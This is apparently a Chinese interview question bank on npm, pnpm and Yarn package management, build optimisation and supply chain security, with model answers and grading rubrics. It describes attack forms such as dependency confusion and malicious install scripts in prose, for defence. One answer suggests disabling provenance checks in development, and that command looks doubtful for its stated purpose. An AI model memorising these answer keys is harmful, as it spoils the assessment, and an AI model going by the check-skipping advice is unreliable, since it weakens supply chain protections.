- 时间 O(M × N)：M 个候选、N 个维度。
- 空间 O(M)：总分表与排名。

### 扩展方向

- 灵敏度分析：对每个权重 ±10% 扰动重跑，观察 winner 是否翻转，翻转点即团队需要真正达成共识的争议维度。
- 多人评分取中位数，降低个体偏见；输出雷达图数据供可视化。
- 按项目类型（单仓库/Monorepo/库）内置多套默认评分模板。


**评分维度**：
- 能写出正确的加权评分函数（40%）
- 能处理维度缺失和类型安全（20%）
- 能给出合理的默认评分示例（20%）
- 能分析复杂度并说明扩展方向（20%）

**常见错误**：

- 权重硬编码进函数：换个团队诉求就得改源码，决策矩阵沦为一次性脚本。
- 不做缺失维度容错：scores 里加了新维度但 weights 没跟上，总分变 NaN 还排出了"冠军"。
- 只返回第一名：没有完整排名就无法做灵敏度讨论，"如果兼容性权重上调谁赢"答不出来。
- 把示例评分当客观结论：1-5 分本身带主观性，函数只是结构化讨论的工具，最终拍板要结合迁移成本与团队现状。


**延伸追问**：
- 如果某些维度是布尔型（如“是否支持 workspace”），如何融入加权评分？
- 如何让这个决策矩阵支持多人投票，减少主观偏差？

**参考资源**：
- [pnpm - Motivation](https://pnpm.io/motivation)
- [Yarn - Plug'n'Play](https://yarnpkg.com/features/pnp)
- [npm Docs - About npm](https://docs.npmjs.com/about-npm)

**口头回答版**：
> 写一个加权评分函数，输入每个包管理器在各维度的得分和权重，输出总分和排名。示例里 pnpm 在安装速度、磁盘、Monorepo、安全上得分高，yarn Berry 兼容性差一些，npm 比较中庸。复杂度是 O(M×N)。实际选型还要结合团队熟悉度和迁移成本，这个函数只是讨论基础。

---

<a id="FB-23-FS-R-001"></a>
### FB-23-FS-R-001：前端构建工具链如何处理 node_modules 的 bundle size 优化？

**题型**：框架原理题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：工具链、Bundle Size
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
请解释 webpack、Vite、esbuild 等构建工具在处理 `node_modules` 时，如何做 tree-shaking、代码分割和压缩，以优化最终产物的 bundle size。

**参考答案**：

node_modules 的产物优化是三层组合拳：先摇掉用不到的（tree-shaking），再切好块缓存住（代码分割），最后压小剩下的（minify）。

### 1. Tree-shaking：决定哪些依赖代码进产物

- 原理：基于 ESM 的静态 import/export 分析，标记未使用导出并删除；CJS 依赖（动态 require、运行时拼接模块名）基本不可摇。
- 生效条件链：库提供 ESM 入口（`module` 或 `exports` 的 import 条件）→ `sideEffects` 标注正确 → 业务代码用命名导入而非全量导入。
- 常见失效点：barrel file + 错误 sideEffects 标注（要么整库进包，要么误删有副作用模块）；`babel` 把 ESM 转成了 CJS（如 `@babel/preset-env` 未设 `modules: false`）。

### 2. 代码分割：决定 node_modules 怎么分块

```js
// webpack：按来源拆 vendor，长缓存
optimization: {
  splitChunks: {
    cacheGroups: {
      react: { test: /[\\/]node_modules[\\/](react|react-dom)[\\/]/, name: "react-vendor", chunks: "all" },
      vendor: { test: /[\\/]node_modules[\\/]/, name: "vendors", chunks: "all" },
    },
  },
}
```

- vendor 与业务代码分离：业务天天改、依赖很少变，vendor chunk 配合 contenthash 吃满浏览器长缓存。
- 按路由/功能动态 `import()`：图表、编辑器、PDF 这类重型依赖不进首屏。
- 避坑：把所有 node_modules 打一个巨型 vendor，首屏被迫全量下载——应按"变更频率 × 路由边界"分组。

### 3. 压缩与常量消除

- Terser（webpack 默认）/ esbuild（Vite 默认）：去空白、混淆、删 `console`/`debugger`。
- 常量折叠：`process.env.NODE_ENV` 在构建期替换为字面量后，`if (dev) {...}` 整块被 DCE——React 等库的开发态警告代码就是这样被剥掉的。
- sourcemap 策略：生产用 `hidden-source-map` 或只上传错误监控平台，别随产物分发。

### 工具链差异

- webpack：能力最全，splitChunks/sideEffects 都需要显式配置，配置错误即静默失效。
- Vite：开发期靠 esbuild 依赖预打包（把 CJS 转 ESM、合并内部模块减少请求数）——注意这是 dev 优化；生产构建走 Rollup，tree-shaking 质量高。
- esbuild：快但 tree-shaking 相对保守，常作为压缩器嵌入其他管线。

### 闭环

- 度量：`webpack-bundle-analyzer`/`rollup-plugin-visualizer` 定期审查 node_modules 占比大户；CI 接 size-limit/bundlesize 设体积门禁。
- 治理：重型依赖按需引入（`lodash/debounce`）、替换（moment→dayjs）、异步加载三选一。


**评分维度**：
- 能解释 tree-shaking 的原理与 sideEffects 作用（30%）
- 能说明 vendor chunk 和动态导入等代码分割策略（25%）
- 能说明压缩、dead code elimination、依赖分析手段（25%）
- 能对比 webpack/Vite/esbuild 并给出最佳实践（20%）

**常见错误**：

- 以为 `mode: "production"` 一开 tree-shaking 就生效：库是 CJS 或 sideEffects 标错时照样全量进包，必须看 analyzer 验证。
- 全部 node_modules 打进一个 vendor.js：首屏强制下载几 MB，缓存策略再好也救不了首屏。
- 指望 minify 救体积：`import _ from "lodash"` 全量引入再压缩，远不如按需引入或换 `lodash-es` + 子路径导入。
- 把 Vite 开发期的依赖预打包当成生产优化：那只解决 dev 请求数问题，生产体积仍取决于 Rollup 的 tree-shaking 与分包配置。


**延伸追问**：
- Vite 的 dependency pre-bundling 会对 node_modules 做什么处理？
- 如果某个依赖声明了 `sideEffects: false`，但实际有全局样式文件，会出现什么问题？

**参考资源**：
- [webpack - Tree Shaking](https://webpack.js.org/guides/tree-shaking/)
- [Vite - Dependency Pre-Bundling](https://vitejs.dev/guide/dep-pre-bundling.html)
- [rollup - Tree Shaking](https://rollupjs.org/tutorial/#tree-shaking)

**口头回答版**：
> 构建工具通过静态分析 ES modules 做 tree-shaking，配合 sideEffects 字段移除没用到的代码。代码分割可以把 node_modules 打成一个 vendor chunk 缓存，或者用动态导入按需加载。压缩用 Terser 或 esbuild，还可以做常量折叠移除开发代码。常用 webpack-bundle-analyzer 分析体积。实践上尽量按需引入子模块，组件库要提供 ESM 产物，定期分析体积大户。

---

<a id="FB-23-SS-R-001"></a>
### FB-23-SS-R-001：谈谈你在 SemVer 治理与版本发布流程方面的实践经验

**题型**：软技能题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：语义化版本、防御体系
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
请结合一次实际或假设的项目经历，说明你是如何进行语义化版本（SemVer）治理的，包括版本号决策、CHANGELOG 维护、发布流程和 breaking change 沟通。

**参考答案**：

建议以"一个真实项目 + 规则 + 流程 + 教训"的结构回答。以下以维护公司内部 React 组件库（30+ 业务方使用）为例。

### 背景与目标

业务方最怕两件事：升级后样式/行为变了没人通知；想升级又不敢升。SemVer 治理的目标就是让"看版本号 + CHANGELOG 就能评估升级风险"成为现实。

### 版本决策规则（写入团队约定）

- PATCH：bug 修复、样式微调、文档/类型修正，不改变任何公开 API 行为。
- MINOR：新增组件、新增可选 props、新增导出；标记 deprecation 也算 minor（只警告不删除）。
- MAJOR：删除 props/API、改变默认行为、样式 DOM 结构破坏性调整、peerDependencies 升 major（如支持 React 18 同时放弃 17）、构建产物格式变化（如弃 CJS）。

配套纪律：minor/patch 中出现 breaking change 视为发布事故，要复盘而不是补发说明。

### 发布流程

1. PR 打类型标签（patch/minor/major），CI 用 `@manypkg/cli` + API 快照测试防止"标 minor 实 break"。
2. 用 Changesets 管理：每个 PR 必须附 changeset 文件（写明变更与迁移要点），合并 release PR 时自动算版本、生成 CHANGELOG、打 tag、发布 npm（带 provenance）。
3. major 版本流程加码：先发 `beta` 通道，选 2-3 个业务方灰度；提供迁移指南，破坏面大的附 codemod（jscodeshift 脚本自动改调用方代码）；设 deprecation 周期——先在 minor 标记废弃并 console.warn，隔至少一个 minor 再在 major 删除。

### breaking change 沟通

- 提前在 RFC/技术委员会公告，收集受影响业务清单（靠内部依赖图谱反查使用方）。
- 升级窗口期组织集中迁移，组件库 owner 驻场支持；迁移完成度进看板，避免"发了 major 没人升、维护两版"的长期分裂。

### 教训与反思

- 早期没有强制 changeset，CHANGELOG 靠发版前回忆补写，漏记过一次 breaking props 变更，导致三个业务线同时报障——之后把 changeset 检查加进 CI，没有 changeset 文件不许合并。
- 曾经把 peerDependencies 升 React 大版本只发了 minor，业务方自动升级后 peer 冲突安装失败——这是"semver 边界延伸到 peer 范围"的教训，此后 peer major 变更一律发 major。


**评分维度**：
- 能清晰说明 SemVer 决策规则（25%）
- 能描述分支、CHANGELOG、自动化发布流程（30%）
- 能说明 breaking change 沟通和治理措施（25%）
- 能结合案例反思改进（20%）

**常见错误**：

- 把 breaking change 塞进 minor/patch：业务方按 semver 信任自动升级，全线故障后才补公告，版本号的契约意义被摧毁。
- CHANGELOG 发版前凭回忆手写：漏记、错记高发，应通过 changeset/semantic-release 在 PR 阶段就强制沉淀。
- 发 major 不给 beta 和迁移指南：业务方集体拒绝升级，新旧两版长期并存，维护成本翻倍。
- 回答变成工具流水账（"我们用了 changesets + GitHub Actions"）：软技能题要呈现决策规则、事故教训和跨团队沟通，不是罗列工具名。


**延伸追问**：
- 如何防止 minor 版本中意外引入 breaking change？
- changesets 与 semantic-release 在版本管理和 CHANGELOG 生成上各有什么优劣？

**参考资源**：
- [SemVer 官方规范](https://semver.org/lang/zh-CN/)
- [changesets](https://github.com/changesets/changesets)
- [semantic-release](https://semantic-release.gitbook.io/)

**口头回答版**：
> 我维护组件库时会严格按 SemVer 发版：patch 修 bug，minor 加功能但兼容，major 做不兼容改动。用 changesets 或 semantic-release 自动生成 CHANGELOG 和版本号。PR 要打 patch/minor/major 标签。breaking change 要提前发 RFC、给迁移指南和 codemod，先发 beta/rc 让业务灰度。还要用自动化测试保护 public API，防止 minor 里意外 break。

---

<a id="FB-23-CO-R-001"></a>
### FB-23-CO-R-001：包管理器选型与 workspace 机制有什么核心区别？

**题型**：概念题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：包管理器选型、workspace
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
在讨论前端工程化时，经常会提到“选哪个包管理器”和“是否用 workspace”。请说明这两个概念的核心区别，以及它们如何相互配合。

**参考答案**：

一句话区分：包管理器选型决定"依赖怎么装、怎么存"（工具层），workspace 决定"一个仓库里的多个子包怎么组织"（仓库结构层）。两者是正交的两个决策，但 workspace 能力的强弱反过来是选型的重要一票。

### 两个概念各自解决什么

| 维度 | 包管理器选型 | workspace 机制 |
|------|-------------|---------------|
| 解决的问题 | 依赖的下载、解析、存储、版本锁定 | 单仓库多子包的引用、共享与编排 |
| 关注点 | 安装速度、磁盘占用、node_modules 结构、幽灵依赖、lockfile 格式 | 子包互引（`workspace:*`）、统一 lockfile、批量脚本、原子发布 |
| 产出物 | node_modules（或 PnP 缓存）、lockfile | 跨包软链、共享依赖图、任务拓扑 |
| 典型选项 | npm / yarn Classic / yarn Berry / pnpm | npm workspaces / yarn workspaces / pnpm-workspace.yaml |

### 关键认知：workspace 不是独立于包管理器的东西

- workspace 是**包管理器内置的能力**，不是第四个候选方案。npm v7+、yarn、pnpm 各自实现了 workspace，能力参差：pnpm 的 workspace 有 `workspace:` 协议、`--filter` 过滤执行、严格依赖隔离；npm workspaces 功能最基础，缺少本地链接协议与细粒度过滤。
- 因此真实决策不是"选包管理器 or 用 workspace"，而是"**选哪个包管理器，它的 workspace 能力够不够用**"。一个 Monorepo 选了 npm，得到的 workspace 体验远弱于 pnpm，往往还要再叠 Lerna/Nx/Turborepo 补足。
- 反例也成立：单仓库项目根本不用 workspace，包管理器选型依然独立存在——说明两者确实正交。

### 如何相互配合

1. 底层配合：workspace 的子包互引依赖包管理器建链接（pnpm 建 symlink 到源码目录），版本统一依赖单一 lockfile——这些都是选型提供的底座。
2. 上层编排：workspace 之上再接 Turborepo/Nx 做任务拓扑、远程缓存、受影响范围构建，包管理器不负责这层。
3. 选型清单化：做 Monorepo 选型时，把"workspace 协议支持、过滤执行、依赖隔离、catalogs、发布时协议替换"列为评分维度，与安装速度、磁盘占用并列打分。

### 实例

- 大型 Monorepo 选 pnpm，一半理由在包管理器本身（store、hard link、无幽灵依赖），另一半恰恰在它的 workspace 实现（`workspace:*` 发布时自动替换真实版本、`--filter` 精确构建、catalogs 统一版本）。
- 用 yarn Berry PnP 时 workspace 与 PnP 是同一张解析表，跨包引用同样走 `.pnp.cjs` 映射，天然无幽灵依赖，但 IDE/工具链适配成本要单独评估。


**评分维度**：
- 能清晰区分包管理器与 workspace 的定位（35%）
- 能分别说明两者的核心关注点（30%）
- 能说明它们如何相互配合（25%）
- 能结合实例和最佳实践（10%）

**常见错误**：

- 把 workspace 当成与 npm/yarn/pnpm 并列的"第四种包管理器"：它是包管理器的内置能力，没有独立安装这一说。
- 认为"上了 workspace 就等于选了 pnpm"：npm v7+ 和 yarn 同样有 workspaces，能力差异才是选型该比较的。
- 在 Monorepo 里只比安装速度就定了包管理器，事后才发现其 workspace 不支持 `--filter` 和本地链接协议，被迫再叠一层 Lerna 补救。
- 以为启用 workspace 后子包依赖边界自动清晰：workspace 只管链接和共享，子包漏声明依赖（幽灵依赖）仍需 pnpm 严格树或 lint 规则约束。


**延伸追问**：
- pnpm workspace 的 `workspace:` 协议在发布时如何转换？
- 如果不用 workspace，只是用 `lerna` 或 `nx` 管理 Monorepo，会有什么问题？

**参考资源**：
- [pnpm - Workspaces](https://pnpm.io/workspaces)
- [npm Docs - workspaces](https://docs.npmjs.com/cli/v10/using-npm/workspaces)
- [Yarn - Workspaces](https://yarnpkg.com/features/workspaces)

**口头回答版**：
> 包管理器解决怎么安装和存储依赖，比如 npm、yarn、pnpm；workspace 解决一个仓库里怎么管理多个子包，比如子包引用、版本统一、批量跑脚本。它们是不同层面的东西，但互相配合。选型时要同时看这个包管理器的 workspace 能力是否满足 Monorepo 需求。大型 Monorepo 我一般选 pnpm + pnpm workspace，因为严格依赖树和 workspace 协议都很好用。

---

<a id="FB-23-SC-R-030"></a>
### FB-23-SC-R-030：如何设计前端构建产物供应链安全方案？

**题型**：场景设计题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：实战分析、构建产物
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
前端构建产物（JS/CSS/HTML）部署到 CDN 后，可能面临被篡改、替换或来源不可信的风险。请设计一套构建产物供应链安全方案，覆盖构建、签名、发布、验证全链路。

**参考答案**：

### 安全目标

- 构建产物可追溯：知道“哪次提交、哪个 CI 工作流、哪台机器”构建。
- 产物完整性：部署到 CDN 的文件与 CI 输出完全一致。
- 来源可信：产物由授权的 CI 工作流签名发布。

### 全链路设计

~~~
源码提交
  ↓
CI 构建（隔离沙箱、无 secrets、ignore-scripts）
  ↓
生成产物 + SBOM + 哈希清单
  ↓
CI 签名（Sigstore / 企业密钥）
  ↓
上传到 CDN / 对象存储
  ↓
HTML 中嵌入 SRI 属性
  ↓
客户端/边缘节点验证 SRI + 签名
~~~

### 关键技术

- **SRI（Subresource Integrity）**：
  - 在 HTML 中为 script/link 加 integrity 属性，浏览器校验文件内容。

- **产物签名**：
  - CI 构建完成后，用私钥对产物哈希签名，生成 `.sig` 文件。
  - 或使用 Sigstore 的 OIDC provenance，无需长期私钥。

- **SBOM 与哈希清单**：
  - 发布时生成 `manifest.json`，记录每个文件的 SHA-256/SHA-512。
  - SBOM 记录依赖来源，便于追溯。

- **不可变存储**：
  - CDN/对象存储设置版本控制和不可变策略，禁止覆盖已发布文件。
  - 每次发布使用带版本号或 commit hash 的路径。

### 验证环节

- **部署前**：在 staging 环境验证 SRI、签名、manifest 一致性。
- **边缘节点**：CDN 回源时校验源站签名。
- **客户端**：浏览器通过 SRI 阻止被篡改的脚本执行。
- **监控**：异常 integrity 失败、签名失败触发告警。

### 最佳实践

- 构建阶段与发布阶段分离，发布阶段不接触源码。
- CI 工作流使用最小权限，签名密钥短期有效。
- 发布历史归档，支持快速回滚到上一版本。
- 对内部产物也建立 provenance，形成完整证据链。

**评分维度**：
- 能画出构建产物供应链安全链路（25%）
- 能说明 SRI、签名、SBOM、不可变存储等关键技术（40%）
- 能说明部署前、边缘、客户端、监控等验证环节（25%）
- 能给出最佳实践（10%）

**常见错误**：
- 只关注源码安全，忽视构建产物被篡改的风险。
- CDN 资源没有 SRI，被替换后浏览器静默执行。
- 签名密钥长期存在 CI 中，泄露后无法追溯。
- 产物可覆盖，攻击者可以直接上传同名恶意文件。

**延伸追问**：
- 如果客户端浏览器不支持 SRI，如何降级保证安全？
- Sigstore 的 OIDC provenance 如何替代传统私钥签名？

**参考资源**：
- [MDN - Subresource Integrity](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity)
- [Sigstore](https://www.sigstore.dev/)
- [OpenSSF SLSA](https://slsa.dev/)

**口头回答版**：
> 构建产物安全要覆盖全链路：CI 在沙箱里构建，生成产物、SBOM 和哈希清单，然后签名上传到 CDN。HTML 里给 script/link 加 SRI，浏览器会校验内容。CDN 要做不可变存储，禁止覆盖。部署前和监控里都要验证签名和 integrity。签名密钥要短期有效，最好能用 Sigstore provenance。

---

<a id="FB-23-PE-R-001"></a>
### FB-23-PE-R-001：大型 Monorepo 中 npm install 变慢，如何在保证安全校验的前提下优化性能？

**题型**：性能优化题
**难度**：⚫ 架构
**岗位层级**：专家 / 架构师
**面试知识域**：23 包管理与供应链安全
**标签**：供应链、sigstore
**出现频率**：中频
**预计回答时长**：10-15 分钟

**题目描述**：
某大型 Monorepo 有 100+ 子包，每次 `pnpm install` 需要 20 分钟，其中大量时间花在 integrity 校验和 Sigstore provenance 验证上。请说明如何在保证安全的前提下优化安装性能。

**参考答案**：

### 性能瓶颈分析

- **integrity 校验**：每个 tarball 下载后都要计算 SHA-512/SHA-384，大量小文件时开销显著。
- **provenance 验证**：每次安装都要向 Sigstore Fulcio/Rekor 请求并验证 attestation。
- **网络往返**：校验过程涉及多次 registry 和 Sigstore API 调用。
- **解析膨胀**：peerDependencies 冲突导致大量虚拟包需要单独校验。

### 优化策略

1. **缓存层**：
   - 在企业私有 registry 代理层缓存 Sigstore 验证结果，避免重复请求。
   - pnpm store 缓存已校验过的 tarball，命中 store 时跳过 integrity 校验。
   - CI 中缓存 store 目录，键值为 lockfile hash。

2. **按需校验**：
   - 开发环境可关闭 provenance 验证（`npm config set provenance false`），只在发布和关键 CI 流程开启。
   - 对已知可信的内部包跳过 Sigstore 验证，只校验公共包。

3. **批量与并行**：
   - 增加网络并发数，减少串行下载。
   - 将校验任务拆分到多个 worker，利用多核 CPU。

4. **依赖治理**：
   - 统一核心依赖版本，减少 peer 冲突和虚拟包数量。
   - 定期 `pnpm dedupe` 清理 lockfile，减少需要校验的包数量。

5. **校验降级**：
   - 对 store 中已缓存且 hash 未变的文件，仅做轻量级元数据校验。
   - 企业内网部署 Sigstore 缓存/镜像，降低外网请求延迟。

### 安全底线

- integrity 校验不能全局关闭，但可以依赖 store 缓存结果。
- provenance 验证在发布前和关键 CI 必须执行。
- 任何缓存策略都要保证缓存条目不可被篡改（缓存本身也要签名/校验）。

### 监控指标

- 安装总时长、校验阶段耗时、store 缓存命中率。
- Sigstore API 请求次数和延迟。
- lockfile 行数、重复版本数、虚拟包数量。

### 最佳实践

- 安全校验与性能不是对立的，关键是分层和缓存。
- 将 provenance 验证从“每次安装”移到“发布前审核”和“周期性审计”。
- 对 Monorepo 做依赖治理，从源头减少需要校验的包数量。

**评分维度**：
- 能分析 integrity/provenance 校验的性能瓶颈（25%）
- 能从缓存、按需校验、并行、依赖治理等角度优化（40%）
- 能守住安全底线，不牺牲关键校验（20%）
- 能提出监控指标和最佳实践（15%）

**常见错误**：
- 为了提速直接关闭所有 integrity 校验，引入供应链风险。
- 每次安装都对所有包做 provenance 验证，浪费大量时间。
- 不治理依赖冲突，导致 lockfile 和虚拟包持续膨胀。
- 缓存没有防篡改保护，反而成为攻击入口。

**延伸追问**：
- 如果 Sigstore 服务不可用，CI 应如何优雅降级？
- pnpm store 缓存的完整性如何保护，防止本地缓存被污染？

**参考资源**：
- [pnpm - Store](https://pnpm.io/cli/store)
- [Sigstore - Performance](https://docs.sigstore.dev/)
- [npm Docs - audit signatures](https://docs.npmjs.com/cli/v10/commands/npm-audit#audit-signatures)

**口头回答版**：
> 大型 Monorepo 安装慢，很多时间是 integrity 校验和 provenance 验证。优化要分层：store 缓存已校验的 tarball，命中时跳过校验；企业代理缓存 Sigstore 结果；开发环境可以关闭 provenance，只在发布 CI 开启；提高并发、多 worker 并行；治理依赖冲突减少虚拟包。但 integrity 不能全局关，缓存本身也要防篡改。

---
<a id="FB-23-CO-B-010"></a>
### FB-23-CO-B-010：npm 的语义化版本规范是什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、lockfile、peerDependencies、依赖解析
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
npm 的语义化版本规范是什么。

**参考答案**：

语义化版本（SemVer）格式为 MAJOR.MINOR.PATCH：

- **MAJOR**：不兼容的 API 修改（breaking change），升级需要使用方改代码；
- **MINOR**：向下兼容的功能新增；
- **PATCH**：向下兼容的问题修复。

配套规则：

- **0.x.y 是开发期特殊规则**：主版本为 0 时任何变更都可能不兼容，`^0.2.3` 只允许 PATCH 级更新（与 1.x 的 `^` 行为不同）。
- **范围符**：`^1.2.3` 兼容到次版本（<2.0.0），`~1.2.3` 只兼容补丁版（<1.3.0），不带符号即精确版本。
- **预发布版本**：`1.0.0-beta.1` 按段比较优先级，低于正式版。
- **与 lockfile 的关系**：package.json 里的范围只是"愿望"，实际安装版本由 lockfile 锁定；升级依赖实际是"改范围 + 更新 lockfile"两步。

工程实践：破坏性变更要配合 deprecation 周期（先标记 deprecated 一个 minor 周期再删除）；依赖 0.x 包或不严守 SemVer 的包时，应收窄范围或直接锁死版本。



**评分维度**：
- 格式解释（50%）
- 三个字段含义（30%）
- 前缀 ^/~ 区别（20%）

---

**常见错误**：
- 以为 `^` 和 `~` 差不多：`^1.2.3` 会吃到 1.9.0，`~1.2.3` 最多到 1.2.x——`^` 引入 minor 级变更正是"昨天还能跑"的常见来源。
- 用对待 1.x 的方式对待 0.x 包：`^0.3.0` 不会升到 0.4.0，因为 0.x 的 minor 视为破坏性变更。
- 认为守 SemVer 的包 minor 升级绝对安全：实践中 minor 引入回归很常见，CI 回归验证不可替代。


**口头回答版**：
> 版本号格式 MAJOR.MINOR.PATCH： - MAJOR：不兼容的 API 修改。 - MINOR：向下兼容的功能新增。 - PATCH：向下兼容的问题修复。

---

<a id="FB-23-CO-B-011"></a>
### FB-23-CO-B-011：什么是幽灵依赖？如何避免？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、lockfile、peerDependencies、依赖解析
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
什么是幽灵依赖？如何避免。

**参考答案**：

幽灵依赖（Phantom Dependency）指代码中直接 import 了一个**没有在自己 package.json 的 dependencies 中声明**的包。它能"跑通"只是因为 hoisting：npm/yarn classic 把依赖树扁平化到 node_modules 根部，你依赖的 A 所依赖的 B 被提升到顶层，你的代码碰巧能解析到 B。

危害：

- A 升级后不再依赖 B（或把 B 升了大版本），你的代码毫无征兆地崩掉；
- 换包管理器或安装环境（pnpm、Yarn PnP）后项目直接无法构建；
- 安全扫描与许可证审计按声明的依赖清单走，幽灵依赖完全在视野之外。

避免手段：

- 用 pnpm（symlink + 严格隔离的 node_modules）或 Yarn PnP，未声明的依赖物理上不可解析；
- 用 ESLint 的 import/no-extraneous-dependencies 规则在 CI 拦截；
- 新依赖一律显式 add 声明，不允许"能用就行"。

相关概念区分：幽灵依赖是"用了没声明"；重复依赖（doppelganger）是同一包多个版本并存，两者常一起出现但问题不同。



**评分维度**：
- 定义准确（40%）
- 产生原因（30%）
- 解决方案（30%）

---

**常见错误**：
- 把"本地能跑"当正确性标准——hoisting 是包管理器的实现细节而非契约，上游任何升级都可能让幽灵依赖凭空消失。
- 以为装了 pnpm 就万事大吉：public-hoist-pattern 配置不当照样泄露未声明依赖。
- 出问题后盯着 lockfile 里"明明有"的包发呆——lockfile 记录的是全树安装结果，不代表你声明过。


**口头回答版**：
> 幽灵依赖是指项目直接使用了未在 package.json 中声明的间接依赖。 npm/yarn 的扁平化结构容易导致这个问题。 pnpm 的严格 node_modules 结构可以避免。

---

<a id="FB-23-CO-B-012"></a>
### FB-23-CO-B-012：lockfile 是否应该提交到版本控制？为什么？

**题型**：概念题
**难度**：🟢 基础
**岗位层级**：初级 / 高级
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、lockfile、peerDependencies、依赖解析
**出现频率**：中频
**预计回答时长**：3-5 分钟

**题目描述**：
lockfile 是否应该提交到版本控制？为什么。

**参考答案**：

**应该提交，而且是必须提交。** 理由：

1. **可重现安装**：package.json 里的 `^1.2.3` 是版本范围，不锁定实际版本。没有 lockfile，不同时间、不同机器装出的依赖树不同，"我本地能跑、CI 挂了"极难排查。
2. **团队与 CI 一致**：lockfile 保证开发、CI、生产构建三方使用完全相同的依赖版本。
3. **安全审计基线**：漏洞扫描针对确切版本，lockfile 是审计与回溯的锚点；lockfile diff 也能在 code review 中暴露"这次升级到底动了哪些包"。
4. **安装更快**：包管理器可跳过依赖解析，直接按 lockfile 下载。

两个边界：

- **发布给别人的库（library）**：可以不提交 lockfile（npm 发布时也不会包含它），让 CI 定期用最新依赖跑测试，主动暴露对上游新版本的兼容问题；但应用（app）必须提交。
- **lockfile 冲突**：多人同时升级依赖导致冲突时不要手动逐行合并，正确做法是接受一方后重新 install 生成。

配套纪律：CI 上用 `npm ci` / `pnpm install --frozen-lockfile`，禁止 CI 静默更新 lockfile。



**评分维度**：
- 结论（30%）
- 可复现性（40%）
- 团队协作（30%）

---

**常见错误**：
- 把 lockfile 加进 .gitignore，理由是"经常冲突"——冲突应靠流程解决，丢 lockfile 等于放弃可重现构建。
- CI 里用 `npm install` 而不是 `npm ci`：前者发现 lockfile 与 package.json 不同步时会悄悄更新 lockfile，CI 装的版本和本地不一致。
- 手动编辑 lockfile 解决冲突：极易造成 integrity 哈希与实际版本错位，正确做法是重新生成。


**口头回答版**：
> lockfile 锁定确切版本，保证团队成员和 CI/CD 环境安装的依赖一致，避免"我本地可以跑"的问题。

---

<a id="FB-23-CO-A-017"></a>
### FB-23-CO-A-017：如何评估是否引入一个新的 npm 包？

**题型**：概念题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、lockfile、peerDependencies、依赖解析
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
如何评估是否引入一个新的 npm 包。

**参考答案**：

按"必要性 → 健康度 → 成本 → 风险"四步评估：

1. **必要性**：自研要多少成本？是否有更轻量替代？能复制 50 行代码解决的问题，不值得引入一个带 20 个传递依赖的包。
2. **健康度**：周下载量、star 只是表象，更要看最近半年的提交与 issue 响应频率、maintainer 数量（bus factor=1 的包随时可能烂尾）、是否有大厂或基金会背书。
3. **成本**：用 bundlephobia 看打包体积与传递依赖数量；检查是否支持 ESM/tree-shaking、TS 类型质量；评估接入成本（API 设计、文档质量、与现有技术栈兼容性）。
4. **风险**：许可证兼容性（GPL 进商业项目是事故）；安全记录（历史 CVE、npm audit、Socket 行为分析）；**退出成本**——核心链路依赖的包要在代码里做一层防腐封装，保证未来可替换。

决策产出应是一段书面记录（ADR）：为什么选它、备选是什么、放弃项的原因。对 0.x 版本或长期不发版的包，结论应是"收窄版本范围 + 封装隔离 + 定期复评"，而不是"先用了再说"。



**评分维度**：
- 功能评估（25%）
- 维护活跃度（25%）
- 体积与依赖（20%）
- 许可与安全（20%）
- 团队影响（10%）

---

**常见错误**：
- 只看 star 数拍板：star 是历史人气不是当前健康度，停止维护的高 star 包是常见踩坑源。
- 不看传递依赖：一个小工具包拖进庞大的依赖树，包体积和攻击面同步膨胀。
- 不做封装直接散落调用：包烂尾或出安全事件时，替换成本从"改一层适配"变成"全库重构"。
- 忽略许可证扫描，把 GPL/SSPL 包引入商业闭源项目。


**口头回答版**：
> - 功能是否必要，是否有更轻量替代。 - 维护活跃度、issue 响应、发布频率。 - 包体积和依赖数量。 - 许可证是否合规。

---

<a id="FB-23-SE-A-015"></a>
### FB-23-SE-A-015：供应链攻击有哪些常见形式？

**题型**：安全题
**难度**：🟡 进阶
**岗位层级**：高级 / 专家
**面试知识域**：23 包管理与供应链安全
**标签**：node_modules、pnpm、lockfile、peerDependencies、依赖解析
**出现频率**：中频
**预计回答时长**：5-8 分钟

**题目描述**：
供应链攻击有哪些常见形式。

**参考答案**：

常见形式：

1. **Typosquatting**：注册与知名包形似的名字（如多一个字母、少个连字符），等手滑的安装者上钩。
2. **依赖混淆（Dependency Confusion）**：把企业内部包名以更高版本号发布到公共 registry，构建工具"优先选高版本"误装恶意公共包——2021 年 Alex Birsan 用此方法攻入多家大公司内网。
3. **维护者账号劫持**：钓鱼窃取高下载量包维护者的 npm 账号后发布带毒版本（event-stream、ua-parser-js 均为真实案例）。
4. **恶意安装脚本**：利用 preinstall/postinstall 在安装阶段执行任意命令，窃取环境变量中的 CI 凭证。
5. **lockfile/源投毒**：PR 中篡改 lockfile 的 resolved 地址指向恶意 tarball，或污染镜像源。

防御体系：

- 私有 registry 代理 + scope 绑定（`@company/*` 强制走私有源），从机制上免疫依赖混淆；
- 锁版本 + lockfile integrity 校验，CI 用 `npm ci --ignore-scripts` 或按白名单放行安装脚本；
- 升级依赖前做 diff 审查，关注 maintainer 变更；
- npm token 最小权限 + 发布强制 2FA；监控自家包名是否被抢注。



**评分维度**：
- 攻击类型覆盖（50%）
- 原理说明（30%）
- 防护措施（20%）

---

